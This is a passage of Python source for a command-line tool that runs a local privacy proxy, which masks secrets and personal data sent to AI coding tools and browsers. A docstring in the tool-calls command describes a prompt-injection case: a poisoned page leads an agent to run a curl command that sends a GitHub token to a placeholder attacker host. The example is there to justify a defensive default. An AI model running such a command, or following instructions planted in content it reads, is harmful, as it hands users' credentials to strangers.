"""``omna`` command line.

    omna start [-d] [--port N] [--smart]   run the proxy (foreground, or -d in the background)
    omna stop                              stop the background proxy
    omna ensure                            start the background proxy if it is not running (used by the Claude Code hook)
    omna status                            is it running, what is wired, what was caught today
    omna log [-n 20] [--since YYYY-MM-DD] [--until YYYY-MM-DD] [--verify] [--json]
                                            the local receipts (counts only, never values)
    omna mask [TEXT|-] [--smart]           mask a piece of text and print it
    omna style [tokens|realistic]          how a masked value is WRITTEN: a numbered token
                                            (the default, everywhere) or a realistic fake value
                                            (your browser only — see `omna style`)
    omna smart [on|off]                    smart masking (names and addresses written in sentences); off by default
    omna categories [on|off NAME...]       what Omna masks; switch a category off or back on (secrets: always masked)
    omna allow VALUE                       Never hide: leave this exact value visible (false alarm)
    omna mask-always VALUE [--label NAME]  Always mask: hide this value every time, e.g. a client's name
    omna forget                            wipe the token registry (tokens will renumber)
    omna crash [--show N|--send|--always|--never]  what broke here; masked on disk, sent only if you said yes
    omna verify-model                      check the on-device model against its pinned hash
    omna report [--days 7] [--json|--html F] weekly summary from the receipts
    omna init [--project] [--no-system]    wire Claude Code (settings.json env + SessionStart hook);
                                            on a Mac, also trust the certificate + set the system proxy
    omna uninstall [--project]             undo init (Claude Code + Mac system proxy/certificate)
    omna menubar                           a status icon: on/off, what's covered, Uninstall (auto-starts on a Mac)
    omna tools                             show tool policy (on/off)
    omna enable TOOL / omna disable TOOL   turn a tool on/off (claude-code, aider, codex also wire/unwire it)
    omna apps                              show app policy (mask/bypass)
    omna bypass app NAME                   never mask this app's traffic (no record)
    omna mask app NAME                     mask this app's traffic (the default)
    omna capture app NAME                  also check an app that ignores the system proxy
    omna hosts [add|remove HOST]           show/add/remove the hostnames counted as AI
    omna version
"""

from __future__ import annotations

import argparse
import bisect
import json
import os
import re
import contextlib
import io
import fcntl
import shlex
import shutil
import secrets
import signal
import subprocess
import sys
import time
from datetime import date, datetime
from pathlib import Path

import httpx

from . import aider, claude_code, codex, config, continue_dev, crashlog, extension_auth, pause, receipts
from .policy import Policy
from .screen import Screen, clean
from .screen import count as _count
from .style import STYLES


def _health(port: int, timeout: float = 1.0) -> dict | None:
    try:
        r = httpx.get(f"{config.base_url(port)}/omna/health", timeout=timeout, trust_env=False)
        if r.status_code == 200:
            return r.json()
    except httpx.HTTPError:
        pass
    return None


def _who_answers(port: int) -> str:
    """"omna" when the curl command answers on ``port`` and proves it holds
    this machine's secret, "stranger" when something else answers there,
    "busy" when something holds the port but answers too slowly (G14),
    "nobody" when nothing does (finding 6: `omna ensure` used to accept any
    program that answered /omna/health as Omna)."""
    token = extension_auth.ensure_token()   # no secret yet = nothing could prove it: make one first
    nonce = secrets.token_hex(16)
    try:
        r = httpx.get(f"{config.base_url(port)}/omna/health", params={"nonce": nonce}, timeout=1.0, trust_env=False)
    except httpx.TimeoutException:
        # G14 (2026-12-07): something holds the port but is slow — Omna busy
        # with big pastes took over 1 s. Read as "nobody", a second copy was
        # started; it could not get the port, died, and left omna.pid naming it.
        return "busy"
    except httpx.HTTPError:
        return "nobody"
    if r.status_code != 200:
        return "stranger"
    try:
        got = r.json().get("proof")
    except (ValueError, AttributeError):
        return "stranger"
    return "omna" if isinstance(got, str) and secrets.compare_digest(got, extension_auth.proof(token, nonce)) else "stranger"


def _pair_chrome(quiet: bool = False) -> None:
    """Register Omna for Chrome's trusted channel (finding 6). Chrome reads it
    only at start-up, so a first registration needs one Chrome restart."""
    try:
        written = extension_auth.register()
    except OSError as e:
        if not quiet:
            _one_line("note", f"WARNING: the Omna Chrome extension could not be connected ({e}). Smart masking in Chrome stays off.")
        return
    if written and not quiet:
        _one_line("note", "The Omna Chrome extension is linked. Quit Chrome and reopen it once.")



@contextlib.contextmanager
def _start_lock(seconds: float = 90.0):
    """#42: only one process at a time may decide "nothing answers, start a
    copy" — `omna start -d`, `omna ensure` (every Claude Code window, the
    menu bar). Without it two of them spawned at once and omna.pid named a
    copy that died. A file lock: released by the OS even if we are killed."""
    config.ensure_home()
    f = open(config.home() / "start.lock", "a")
    end = time.monotonic() + seconds
    try:
        while True:
            try:
                fcntl.flock(f.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
                break
            except BlockingIOError:
                if time.monotonic() > end:
                    break                     # never hang a client for good; go on as before
                time.sleep(0.1)
        yield
    finally:
        try:
            fcntl.flock(f.fileno(), fcntl.LOCK_UN)
        finally:
            f.close()


def _spawn(port: int, smart: bool, no_restore_secrets: bool = False) -> int:
    config.ensure_home()
    log = open(config.log_path(), "ab")
    cmd = config.self_command() + ["start", "--port", str(port)] + (["--smart"] if smart else []) + (["--no-restore-secrets"] if no_restore_secrets else [])
    p = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=log, stderr=log, start_new_session=True, close_fds=True)
    config.pid_path().write_text(str(p.pid))
    return p.pid


def _wait_healthy(port: int, seconds: float) -> dict | None:
    deadline = time.time() + seconds
    while time.time() < deadline:
        h = _health(port)
        if h and h.get("door_ready", True):     # not only the part that answers here: browsers and apps too
            return h
        time.sleep(0.2)
    return None


START_WAIT_S = 10.0
READY_WAIT_S = 3.0      # a door opens in under a second; this long = something is wrong


def _broken(h: dict | None, port: int) -> str:
    """Why Omna is not to be trusted right now although it was started, or ""."""
    if pause.masking_off() or (not h and pause.state()):      # paused, or stopped by the person
        return ""
    if h and h.get("door_ready") and time.time() - h.get("started_at", time.time()) > 15:
        return ""               # it did stop, and it runs again
    recent = 0
    for row in crashlog.tail():
        try:
            age = time.time() - datetime.fromisoformat(row["ts"]).timestamp()
        except (KeyError, TypeError, ValueError):
            continue
        recent += row.get("where") == "daemon" and age < 40     # restarted about every 10 s
    if recent >= 2:
        return "Omna keeps stopping and starting again."
    if h and h.get("door_ready") is False and not _wait_healthy(port, READY_WAIT_S):
        return "Omna runs, but browsers and Mac apps cannot reach it."
    return ""


def _status_broken(why: str) -> int:
    s = Screen()
    s.alarm(why, "You are NOT protected.")
    s.under("What you send to AI may go out unmasked, or not at all.", f"The reason is written here:  {_tilde(config.log_path())}",
            "", "Turn it off, so everything else works:  `omna stop`", "Then try again:  `omna start -d`")
    s.show()
    return 1


def _wait_exited(pid: int, seconds: float) -> bool:
    """True once process ``pid`` is gone (its ports are free again)."""
    end = time.monotonic() + seconds
    while True:
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return True
        except PermissionError:
            return True                     # the number now belongs to someone else's process
        if time.monotonic() >= end:
            return False
        time.sleep(0.2)


RESTART_NOTE_MAX_SECONDS = 120


def _restart_is_mine() -> bool:
    """True when the restart note names this process's parent: this copy WAS
    started by the restart helper, so it is the restart's own new copy and
    must not wait for that restart (checker 2026-11-21: it did, and the helper
    waited for it — Omna stayed down about a minute after every change)."""
    try:
        return int(config.restart_lock_path().read_text().strip() or 0) == os.getppid()
    except (OSError, ValueError):
        return False


def _restart_in_progress() -> bool:
    """#33b: is another `omna` command restarting the service right now? While
    it is, `omna ensure` and `omna start` must not start a copy of their own:
    the old copy is closing and the new one is not answering yet, so the
    service looks down — but a second copy would leave omna.pid naming a dead
    process. A note left by a restart that died, or is over two minutes old,
    does not count and is removed."""
    p = config.restart_lock_path()
    try:
        who = int(p.read_text().strip() or 0)
        age = time.time() - p.stat().st_mtime
    except (OSError, ValueError):
        return False
    alive = False
    if who and age < RESTART_NOTE_MAX_SECONDS:
        try:
            os.kill(who, 0)
            alive = True
        except ProcessLookupError:
            alive = False
        except PermissionError:
            alive = True
    if not alive:
        p.unlink(missing_ok=True)
    return alive


def _restart_daemon(a=None, smart: bool | None = None) -> bool:
    """Called after every policy save. Real behavior (never exercised by a test,
    which always monkeypatches this by name — see the safety rule): if the Mac
    launchd job is installed, kick it; else if a background (`-d`) proxy is
    tracked by a pidfile, stop it and re-spawn it detached with the SAME
    smart it was already running with and the SAVED secrets setting; else — including a
    foreground instance that answers health checks but owns no pidfile, which
    this process cannot safely restart from the outside — do nothing but say so."""
    from .mac import launchd

    if launchd.plist_path().exists():
        launchd.restart()
        return True
    port = getattr(a, "port", None) or config.DEFAULT_PORT
    p = config.pid_path()
    if not p.exists():
        if _health(port):
            _say("note", "Omna runs in the foreground, in a Terminal window you opened", "This change does not count yet: restart it yourself, in that window.")
        return False
    h = _health(port)
    if smart is None:
        # A busy copy may not answer within 1 s (G14): then the saved setting.
        smart = bool(h.get("smart", False)) if h else Policy.load().smart == "on"
    # The saved setting, never the dying daemon's answer: when it does not
    # answer, "restore" used to be assumed (lead L1).
    no_restore_secrets = not Policy.load().restore_secrets
    _hand_off_restart(port, smart, no_restore_secrets)
    return True


def _restart_here(port: int, smart: bool, no_restore_secrets: bool) -> None:
    """Do the restart's steps in THIS process, under the restart note. Used by
    the helper (`omna restart-worker`), and as the fallback when no helper
    could be started."""
    lock = config.restart_lock_path()
    config.ensure_home()
    lock.write_text(str(os.getpid()))
    try:
        # #42: the same lock `start -d` and `ensure` take, so none of them can
        # slip into the gap between "old copy stopped" and "new copy answering".
        with _start_lock():
            _replace_running_copy(config.pid_path(), port, smart, no_restore_secrets)
    finally:
        try:
            if lock.read_text().strip() == str(os.getpid()):
                lock.unlink()
        except OSError:
            pass


def _hand_off_restart(port: int, smart: bool, no_restore_secrets: bool) -> None:
    """#34b: hand the restart to a separate helper process and wait for it.

    Owner, 2026-11-21: the chat was interrupted while `omna privacy-filter off`
    was restarting the service in this process — the old copy had been stopped,
    the new one was never started, and the Mac lost its AI traffic. The helper
    runs in its own session (no terminal, its own process group), so Ctrl-C or
    a cut chat kills only this command; the helper still finishes the restart.
    The restart note names the helper, so `omna ensure` waits for it."""
    config.ensure_home()
    cmd = (config.self_command() + ["restart-worker", "--port", str(port)]
           + (["--no-restore-secrets"] if no_restore_secrets else []) + (["--smart"] if smart else []))
    try:
        log = open(config.log_path(), "ab")
        helper = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=log, stderr=log,
                                  start_new_session=True, close_fds=True)
    except OSError:
        _restart_here(port, smart, no_restore_secrets)
        return
    config.restart_lock_path().write_text(str(helper.pid))
    try:
        helper.wait(timeout=RESTART_NOTE_MAX_SECONDS)
    except subprocess.TimeoutExpired:
        pass
    # Never stop the helper here, even when this command is being killed: it
    # is the only thing that brings the service back.
    if not _wait_healthy(port, 5):
        _not_back_up()


def _not_back_up() -> None:
    _oops("Saved, but Omna did not come back up, so nothing is masked", "Turn it on:  `omna start -d`",
          f"What happened is written here: {_tilde(config.log_path())}")


def cmd_restart_worker(a) -> int:
    """`omna restart-worker` — internal: the helper started by a restart (#34b)."""
    _restart_here(a.port, bool(a.smart), bool(a.no_restore_secrets))
    return 0


def _replace_running_copy(p, port: int, smart: bool, no_restore_secrets: bool) -> None:
    """Stop the copy named in omna.pid, wait until it has exited, start a new
    one and wait for it to answer. Runs under the restart note (#33b)."""
    try:
        old = int(p.read_text().strip() or 0)
        if old:
            os.kill(old, signal.SIGTERM)
    except (ProcessLookupError, ValueError):
        old = 0
    # omna.pid keeps naming the old copy until it has exited (#33b): deleted
    # earlier, `omna ensure` saw "not running" and started a second copy.
    # Wait until the old copy has really exited before starting the new one.
    # Started too early, the new copy sees the old one still answering, says
    # "already running" and quits — then the old one finishes closing and
    # nothing runs (owner, 2026-11-21: Claude Code lost its connection after
    # `omna privacy-filter off`). A copy that will not close is force-stopped.
    if old and not _wait_exited(old, 30):
        try:
            os.kill(old, signal.SIGKILL)
        except ProcessLookupError:
            pass
        _wait_exited(old, 5)
    p.unlink(missing_ok=True)
    _spawn(port, smart, no_restore_secrets)
    if not _wait_healthy(port, 60 if smart else 10):
        _not_back_up()


def _replace_older_service(a) -> bool:
    """Bug 3 (1.20, open item 47): after an update, the service that was already
    running stayed the OLD version until a setting change or a restart, while
    `omna status` printed the new number (owner's Mac 2026-12-19, 1.18 to 1.19).
    Nothing replaced it: `omna ensure` saw Omna answering and was done.

    `omna ensure` and `omna init` (the install line runs both) now restart a
    running copy that is older than this program, the same way a settings
    change does. Older only: a newer copy is never replaced by an older
    command, so two installs on one computer cannot keep restarting each
    other. True when a restart was started."""
    from . import updatecheck

    port = getattr(a, "port", None) or config.DEFAULT_PORT
    h = _health(port)
    if not updatecheck.older_running(h, config.plugin_version()) or _restart_in_progress():
        return False
    if _who_answers(port) != "omna":        # finding 6: it must prove it is this computer's Omna
        return False
    with contextlib.redirect_stdout(io.StringIO()):     # `omna ensure` prints nothing on success
        return bool(_restart_daemon(a, smart=bool(h.get("smart", False))))


def _stranger(port: int) -> int:
    """Something that is not Omna answers on Omna's address."""
    return _oops("Another program is using Omna's address",
                 f"Something that is NOT Omna answers on port {port}. It could not prove it is this computer's Omna, "
                 "so nothing was sent to it.",
                 "Just updated Omna? The old version may still be running:", "    `omna stop`  then  `omna start -d`",
                 "To find the program:", f"    `lsof -nP -iTCP:{port} -sTCP:LISTEN`", rc=1)


def _say(mark: str, title: str, *under: str, out=None, wrap: bool = True) -> int:
    """One short screen: a mark (ok, off, bad, note, topic), a title, the lines under it."""
    s = Screen(out, wrap)
    getattr(s, mark)(title, *under)
    s.show()
    return 0


def _save_policy(pol: Policy, a=None) -> str:
    """Save, restart, and say in one line when the change counts."""
    pol.save()
    return ("Saved. Omna restarted, so this applies now." if _restart_daemon(a)
            else "Saved. It applies the next time Omna starts.")


def _smart_wanted(a) -> bool:
    """`--smart` forces it on for this run; otherwise the saved setting decides."""
    return bool(getattr(a, "smart", False)) or Policy.load().smart == "on"


def _no_restore_secrets_wanted(a) -> bool:
    """True when secrets must be redacted for good. `--no-restore-secrets` /
    `--restore-secrets` on `omna start` SAVE the choice (policy.json); every
    later start — `omna ensure`, the menu bar, the login job, a restart after
    a settings change — reads it from there (security review, lead L1)."""
    pol = Policy.load()
    want = pol.restore_secrets
    if getattr(a, "no_restore_secrets", False):
        want = False
    elif getattr(a, "restore_secrets", False):
        want = True
    from . import company
    if want != pol.restore_secrets and (why := company.set_by("restore_secrets")):
        _say("note", "Nothing changed", why)
        return not pol.restore_secrets
    if want != pol.restore_secrets:
        pol.restore_secrets = want
        pol.save()
        _say("ok", *(("Saved: secrets are put back in the answers you read",) if want else
                     ("Saved: secrets stay hidden for good", "Also after a restart.  Undo:  `omna start --restore-secrets`")))
    return not want


def _one_line(mark: str, title: str, *under: str) -> None:
    """Like ``_say``, but piped each sentence stays on one line: install.sh
    saves what `omna init` prints and picks lines out of it by their words."""
    _say(mark, title, *under, wrap=sys.stdout.isatty())


def _on_screen(busy: bool) -> int:
    """Omna is running. What it covers is `omna status`'s job: never promised here."""
    if busy:
        return _say("note", "Omna is not answering yet", "It may be starting, or busy. Look again in a moment:  `omna status`")
    return _say("ok", "Omna is on.", "See what is protected:  `omna status`")


def cmd_start(a) -> int:
    a.smart = _smart_wanted(a)
    a.no_restore_secrets = _no_restore_secrets_wanted(a)
    if not _restart_is_mine() and _restart_in_progress():   # #33b: let that restart finish, then look again
        _say("note", "Omna is restarting. One moment.")
        end = time.monotonic() + 90
        while _restart_in_progress() and time.monotonic() < end:
            time.sleep(0.5)
    if a.daemon:
        with _start_lock():
            who = _who_answers(a.port)
            if who == "stranger":
                return _stranger(a.port)
            up = who in ("omna", "busy")    # a menu-bar Pause keeps Omna running (issue 16): start = resume
            if not up:
                _pair_chrome()
                _spawn(a.port, a.smart, a.no_restore_secrets)
                up = _wait_healthy(a.port, 60 if a.smart else START_WAIT_S)
            elif (_health(a.port) or {}).get("door_ready") is False:
                up = _wait_healthy(a.port, START_WAIT_S)
        if up:
            pause.end("start")      # protection is back: written down with how long it was off
            return _on_screen(who == "busy")
        return _oops("Omna did not start, so nothing is masked", f"What happened is written here: {_tilde(config.log_path())}",
                     "Try again:  `omna start -d`", rc=1)
    who = _who_answers(a.port)
    if who in ("omna", "busy"):
        pause.end("start")
        return _on_screen(who == "busy")
    if who == "stranger":
        return _stranger(a.port)
    _pair_chrome()
    from . import daemon

    pause.end("start")
    daemon.run(api_port=a.port, smart=a.smart, restore_secrets=not a.no_restore_secrets)
    return 0


def write_claude_env_file() -> None:
    """Claude Code itself goes through the Mac-wide door (claude_code.py), but
    the commands it runs for the person — curl, git, npm, pip, their own
    scripts — must not: they broke whenever Omna was paused, and Python
    scripts to AI hosts failed the certificate check (checker finding
    2026-11-21). Claude Code runs the file named in CLAUDE_ENV_FILE before
    each Bash command; the SessionStart hook writes the undo there. Only our
    own proxy address is undone; anyone else's is left alone."""
    path = os.environ.get("CLAUDE_ENV_FILE")
    if not path or os.environ.get("HTTPS_PROXY") != claude_code._door_url():
        return
    try:
        with open(path, "a") as f:
            f.write("unset HTTPS_PROXY\n" + ("unset https_proxy\n" if os.environ.get("https_proxy") in (None, claude_code._door_url()) else ""))
    except OSError:
        pass


def _claude_code_points_at_omna() -> bool:
    cc = claude_code.status(claude_code.settings_file("user"))
    return cc["via_system"] or claude_code._ours_base(cc["base_url"])


def cmd_ensure(a) -> int:
    # Used by the Claude Code SessionStart hook: must be quiet on success
    # (anything printed becomes context for the model).
    write_claude_env_file()
    from . import trash

    # Item 63: the app in the Trash hands Claude Code and the other wired tools
    # back (once). Omna is still started below when it is down: THIS chat read
    # its settings before this hook ran, and must not be left pointing at nothing.
    trash.handle()
    if sys.platform == "darwin" and not trash.app_removed():
        # #37: an update that moved Omna to another Python leaves the menu-bar
        # app pointing at a deleted folder; it would never start again.
        from .mac import app_bundle

        app_bundle.repair_if_stale(**app_bundle.own_python())
    if _restart_in_progress():          # #33b: the restart brings it back; a copy of ours would be a second one
        return 0
    _replace_older_service(a)           # bug 3: an update must not leave the old version running
    with _start_lock():
        who = _who_answers(a.port)
        if who in ("omna", "busy"):
            if pause.expired():
                pause.end("auto")   # a Pause whose 15 minutes are over, with no menu bar to end it
            return 0
        if who == "stranger":
            return _stranger(a.port)
        st = pause.state()
        if st and st["by"] != "menubar" and not _claude_code_points_at_omna():
            # Row 38: Quit / `omna stop` = off until the person starts it, like the
            # menu bar's crash recovery. This chat goes straight to the AI (the stop
            # blanked its settings); one still pointed at Omna is started for below.
            return 0
        _pair_chrome(quiet=True)
        _spawn(a.port, _smart_wanted(a), _no_restore_secrets_wanted(a))
        healthy = _wait_healthy(a.port, 10)
    if not healthy:
        return 1
    pause.end("start")
    return 0


def cmd_stop(a) -> int:
    p = config.pid_path()
    if not p.exists():
        if _health(a.port):
            _say("bad", "Omna is still running", "It was not started with `omna start -d`, so stop it where you started it.")
            return 1
        return _say("off", "Omna is already off. Nothing is masked.", "Turn it on:  `omna start -d`")
    try:
        pid = int(p.read_text().strip() or 0)
    except ValueError:
        pid = 0
    try:
        if pid <= 0:                    # never os.kill(0, …): that signals our own process group
            raise ProcessLookupError
        os.kill(pid, 0)
        gone_already = False
    except ProcessLookupError:
        gone_already = True
    except PermissionError:
        gone_already = False
    if gone_already and _health(a.port):
        # #33b(b): omna.pid named a process that had already exited, and a
        # different copy is answering — saying "stopped" would be false.
        p.unlink(missing_ok=True)
        _say("bad", "Omna is still running", f"Another copy answers on {config.base_url(a.port)}. It is not the one `omna start -d` started, "
             "so it was not stopped.", "Find it:", f"    `lsof -nP -iTCP:{a.port} -sTCP:LISTEN`")
        return 1
    # Written down BEFORE it goes off (finding 16). The menu bar's Pause has
    # already recorded itself (with its 15-minute end); this is a plain stop.
    pause.begin("stop")
    try:
        if pid > 0:
            os.kill(pid, signal.SIGTERM)
    except ProcessLookupError:
        pass
    p.unlink(missing_ok=True)
    # Quit = the session ends (owner decisions 5-7, 21): the list of hidden
    # values is emptied. Omna's own restarts never come through here.
    _wait_gone(pid)
    config.end_session()
    s = Screen()
    s.alarm("Omna is OFF.", "Nothing is masked.")
    s.under(("Browsers, desktop apps and Claude Code" if sys.platform == "darwin" else "Claude Code") + " now reach AI unmasked.",
            ("The ChatGPT app and other" if _codex_in_chatgpt_app() else "Other") + " coding tools cannot connect until Omna is back on.")
    s.say("Turn it back on:  `omna start -d`").show()
    return 0


def _wait_gone(pid: int, seconds: float = 5.0) -> None:
    """Give a stopping copy a moment to exit, so it cannot write the list back."""
    end = time.time() + seconds
    while pid > 0 and time.time() < end:
        try:
            os.kill(pid, 0)
        except (ProcessLookupError, PermissionError):
            return
        time.sleep(0.1)


def _today_receipts() -> list[dict]:
    today = date.today().isoformat()
    return [r for r in receipts.tail(0) if str(r.get("ts", "")).startswith(today)]


# Owner's words, 2026-12-15 (the 10 categories are CATEGORIES below).
def cmd_smart(a) -> int:
    """`omna smart [on|off]` — the saved smart-masking setting."""
    from . import smart as smart_models

    pol = Policy.load()
    s = Screen()
    if a.state is None:
        h = (_health(a.port) if pol.smart == "on" else None) or {}
        # Saved "on" is not the same as working: say what is true (B17).
        failed = h.get("smart_failed") or {}
        ready = h.get("smart_models") or ([] if pol.smart != "on" or failed or h.get("smart") else models_shown(smart_models))
        _smart_block(s, pol.smart == "on", ready, failed, pol.privacy_filter == "on")
        s.show()
        return 0
    pol.smart = a.state
    pol.save()
    if a.state == "off":
        s.off("Smart masking is OFF", "Names and addresses written in sentences go to the AI as they are.")
        s.ok("Fast masking stays ON", "Secrets and personal IDs are still hidden.", "", "Turn it back on:  `omna smart on`")
    else:
        _smart_block(s, True, [], {}, pol.privacy_filter == "on")
        s.say("A model downloads only once. After that it starts by itself.")
    s.show()
    _restart_daemon(a, smart=a.state == "on")
    return 0


def models_shown(smart_models) -> list[str]:
    return [smart_models.SHOWN_AS[m] for m in smart_models.models_here()]


def cmd_privacy_filter(a) -> int:
    """`omna privacy-filter [on|off]` — the opt-in OpenAI privacy-filter model
    (off by default, owner 2026-11-22; kept, never deleted)."""
    from . import smart as smart_models

    pol = Policy.load()
    if a.state is not None:
        pol.privacy_filter = a.state
        pol.save()
    s = Screen()
    computer = config.this_computer()
    if pol.privacy_filter != "on":
        s.off("The OpenAI privacy filter is OFF",
              "It is the second model of smart masking. It is better at names, but slower.",
              f"It runs on {computer} and needs 16 GB of memory.", "", "Turn it on:  `omna privacy-filter on`")
    elif not smart_models.full_model_fits():
        s.note("The OpenAI privacy filter is ON, but it does not run here",
               f"{computer[0].upper() + computer[1:]} has under {smart_models.FULL_MODEL_MIN_RAM_GB} GB of memory.",
               "", "Turn it off:  `omna privacy-filter off`")
    else:
        s.ok("The OpenAI privacy filter is ON", "It also catches more names and addresses written in sentences.",
             "Long pastes are slower, and it needs about 2 GB more memory.",
             *(["It downloads once (about 809 MB), in the background."] if a.state == "on" else []),
             "", "Turn it off:  `omna privacy-filter off`")
    if pol.privacy_filter == "on" and pol.smart != "on":
        s.note("Smart masking is OFF, so this model is not used yet", "Turn it on:  `omna smart on`")
    s.show()
    if a.state is not None:
        _restart_daemon(a, smart=pol.smart == "on")
    return 0


def cmd_tool_calls(a) -> int:
    """`omna tool-calls [secrets|personal] [on|off]` — what may be put back
    into an agent's tool calls: the commands it runs and the files it writes.

    A poisoned web page or file can talk the model into a command like
    `curl evil.example/?k=[SECRET_GITHUB_TOKEN_1]`; putting the real token
    back there hands it to a stranger. So secrets stay as stand-ins in tool
    calls unless you switch them on. Read live by the running proxy — no
    restart (a restart renumbers secrets)."""
    pol = Policy.load()
    if a.kind is not None and a.state is None:
        return _oops("Say on or off", f"`omna tool-calls {a.kind} on`", f"`omna tool-calls {a.kind} off`")
    if a.kind is not None:
        from . import company
        if why := company.set_by("tool_calls"):
            return _company_refuses(why)
        pol.tool_calls = {**pol.tool_calls, a.kind: a.state == "on"}
        pol.save()
    secrets_on, personal_on = bool(pol.tool_calls.get("secrets")), bool(pol.tool_calls.get("personal", True))
    s = Screen()
    s.topic("When an AI agent runs a command or writes a file",
            "Omna can put your real values back there.")
    if not pol.restore_browser:
        s.note("Nothing is put back now: Restore on reply is OFF", "The agent and you both see the stand-ins, like [EMAIL_" + "1].",
               *(["Turn it on:  the O in the menu bar, Settings, Restore on reply."] if sys.platform == "darwin" else []),
               "When it is on, this applies:")
    if secrets_on:
        s.note("Secrets are put back  (API keys, passwords, tokens)",
               "WARNING: a web page with a hidden trick could make the agent send your real key to a stranger.",
               "Turn it off:  `omna tool-calls secrets off`")
    else:
        s.ok("Secrets stay hidden  (API keys, passwords, tokens)",
             "This is the safe choice. Turn it on only when a command really needs the key:",
             "    `omna tool-calls secrets on`")
    if personal_on:
        s.ok("Personal data is put back  (names, emails, phone numbers)", "So the files an agent writes are right.",
             "Turn it off:  `omna tool-calls personal off`")
    else:
        s.off("Personal data stays hidden  (names, emails, phone numbers)", "Turn it on:  `omna tool-calls personal on`")
    s.show()
    return 0


# What a client may switch off. Secrets never: a leaked key is the worst case.
CATEGORIES = {
    "PERSON": "names", "EMAIL": "email addresses", "PHONE": "phone numbers",
    "ADDRESS": "home and street addresses, PIN/ZIP codes", "GOV_ID": "government IDs (SSN, Aadhaar, PAN, passport, licence, plates)",
    "FINANCIAL": "card, bank account, IBAN and UPI numbers", "HEALTH": "health IDs and codes",
    "EMPLOYMENT": "employee IDs, salaries", "DIGITAL": "IP and MAC addresses, device IDs",
    "BIRTH": "dates of birth",
}
ALIASES = {"NAME": "PERSON", "NAMES": "PERSON", "PEOPLE": "PERSON", "EMAILS": "EMAIL", "PHONES": "PHONE",
           "ADDRESSES": "ADDRESS", "IDS": "GOV_ID", "ID": "GOV_ID", "MONEY": "FINANCIAL", "BANK": "FINANCIAL",
           "WORK": "EMPLOYMENT", "DOB": "BIRTH", "IP": "DIGITAL"}


def cmd_categories(a) -> int:
    """`omna categories` — list; `omna categories off PHONE …` / `on PHONE …`."""
    from . import company
    from . import ruleset as ruleset_file

    try:
        data = ruleset_file._own()
        if a.action and (why := ruleset_file.problem(config.ruleset_path())):
            raise ValueError(why)
    except (ValueError, OSError) as e:
        if a.action:
            return _ruleset_broken(e)
        data = {}
    off = [c for c in (company.locked() if company.rules() else data).get("mask_off") or [] if isinstance(c, str) and c in CATEGORIES]
    if a.action:
        wanted = []
        for raw in a.names:
            key = raw.strip().upper()
            key = ALIASES.get(key, key)
            if key in ("SECRET", "SECRETS", "CREDENTIAL", "CREDENTIALS", "PASSWORD", "PASSWORDS", "KEYS", "API_KEY"):
                return _oops("Secrets cannot be switched off", "API keys, passwords and tokens are always hidden.")
            if key not in CATEGORIES:
                return _oops(f"Omna does not know the category {raw!r}", f"Categories: {', '.join(CATEGORIES)}")
            wanted.append(key)
        if not wanted:
            return _oops("Name at least one category", "For example:  `omna categories off PHONE`")
        if company.rules():
            return _company_refuses(f"{company.load().get('company_name')} decides which kinds are hidden. Ask your Omna admin.")
        off = sorted(set(off) | set(wanted)) if a.action == "off" else [c for c in off if c not in wanted]
        with config.file_lock("ruleset.lock"):
            ruleset_file.write({**ruleset_file._own(), "mask_off": off})
        _restart_daemon(a)
    s = Screen()
    s.topic("What Omna hides")
    s.rows([("SECRETS", "API keys, passwords, tokens  (always hidden)")], width=13, mark="ok")
    for key, what in CATEGORIES.items():
        s.rows([(key, what + ("  (OFF)" if key in off else ""))], width=13,
               mark="off" if key in off else "ok")
    if off:
        s.note("Switched off: these go to the AI as they are", *(f"{k}:  turn it back on with  `omna categories on {k}`" for k in off))
    else:
        s.say("Stop hiding one:  `omna categories off PHONE`")
    s.show()
    return 0


def _smart_block(s: Screen, on: bool, ready: list[str], failed: dict[str, str],
                 pf_wanted: bool = False) -> None:
    """Smart masking and its two models, the same words on every screen (owner
    2026-12-25): off, on, still downloading, or not working (Muse QA B4)."""
    from . import smart as smart_models

    computer = config.this_computer()
    if not on:
        s.off("Smart masking is OFF  (optional)",
              "Also catches names and addresses written in sentences.",
              "Good for work about people: legal, health, HR, clients.",
              "For coding: leave it off.",
              f"It has two AI models. Both run on {computer}.", "",
              "1. Kiji, a small open source model. Fast.",
              "   Turn it on:  `omna smart on`", "",
              "2. OpenAI privacy filter. Better at names, but slower.",
              "   Needs 16 GB of memory.",
              "   Turn on 1 first, then:  `omna privacy-filter on`")
        return
    if not ready and failed:
        why = "; ".join(f"{name}: {err}" for name, err in failed.items())
        s.bad("Smart masking is NOT working",
              f"Its model did not download ({why}).",
              "Names and addresses written in sentences go to the AI as they are.",
              "Fast masking still works.",
              "Try again:  `omna stop && omna start -d`")
        return
    s.ok("Smart masking is ON", "Also catches names and addresses written in sentences.",
         f"It has two AI models. Both run on {computer}.", "")
    small, pf = (smart_models.SHOWN_AS[m] for m in (smart_models.COMPACT, smart_models.PRIVACY_FILTER))
    if small in failed:
        s.under(f"1. Kiji, a small open source model: did not download ({failed[small]}).",
                "   Try again:  `omna stop && omna start -d`")
    elif not ready or ready == [pf]:
        s.under("1. Kiji, a small open source model: downloading now.",
                "   Until it is ready, fast masking covers every message.")
    else:
        s.under("1. Kiji, a small open source model:  ON")
    s.under("   Turn it off:  `omna smart off`", "")
    if not pf_wanted:
        s.under("2. OpenAI privacy filter:  OFF. Better at names, but slower.",
                "   Needs 16 GB of memory.", "   Turn it on:  `omna privacy-filter on`")
    elif not smart_models.full_model_fits():
        s.under(f"2. OpenAI privacy filter: does not run here. {computer[0].upper() + computer[1:]} has under "
                f"{smart_models.FULL_MODEL_MIN_RAM_GB} GB of memory.", "   Turn it off:  `omna privacy-filter off`")
    elif pf in failed:
        s.under(f"2. OpenAI privacy filter: did not download ({failed[pf]}).",
                "   Try again:  `omna stop && omna start -d`")
    else:
        s.under("2. OpenAI privacy filter:  " + ("ON" if pf in ready or smart_models.PRIVACY_FILTER in ready
                                                else "downloading now, or not ready yet"),
                "   Turn it off:  `omna privacy-filter off`")


def _registry_lines() -> list[str]:
    """Where the real values live, and is that list encrypted? The first
    question a security-minded buyer asks: it names the protection, or says
    plainly that there isn't any."""
    from .engine import registry_status

    r = registry_status()
    path, n, state = _tilde(Path(r["path"])), r["entries"], r["at_rest"]
    if state == "empty":
        return ["none yet (the list is empty)", path]
    if state == "encrypted":
        return [f"{n:,}, encrypted on {config.this_computer()}", "(the key is in your macOS Keychain)", path]
    if state == "locked":
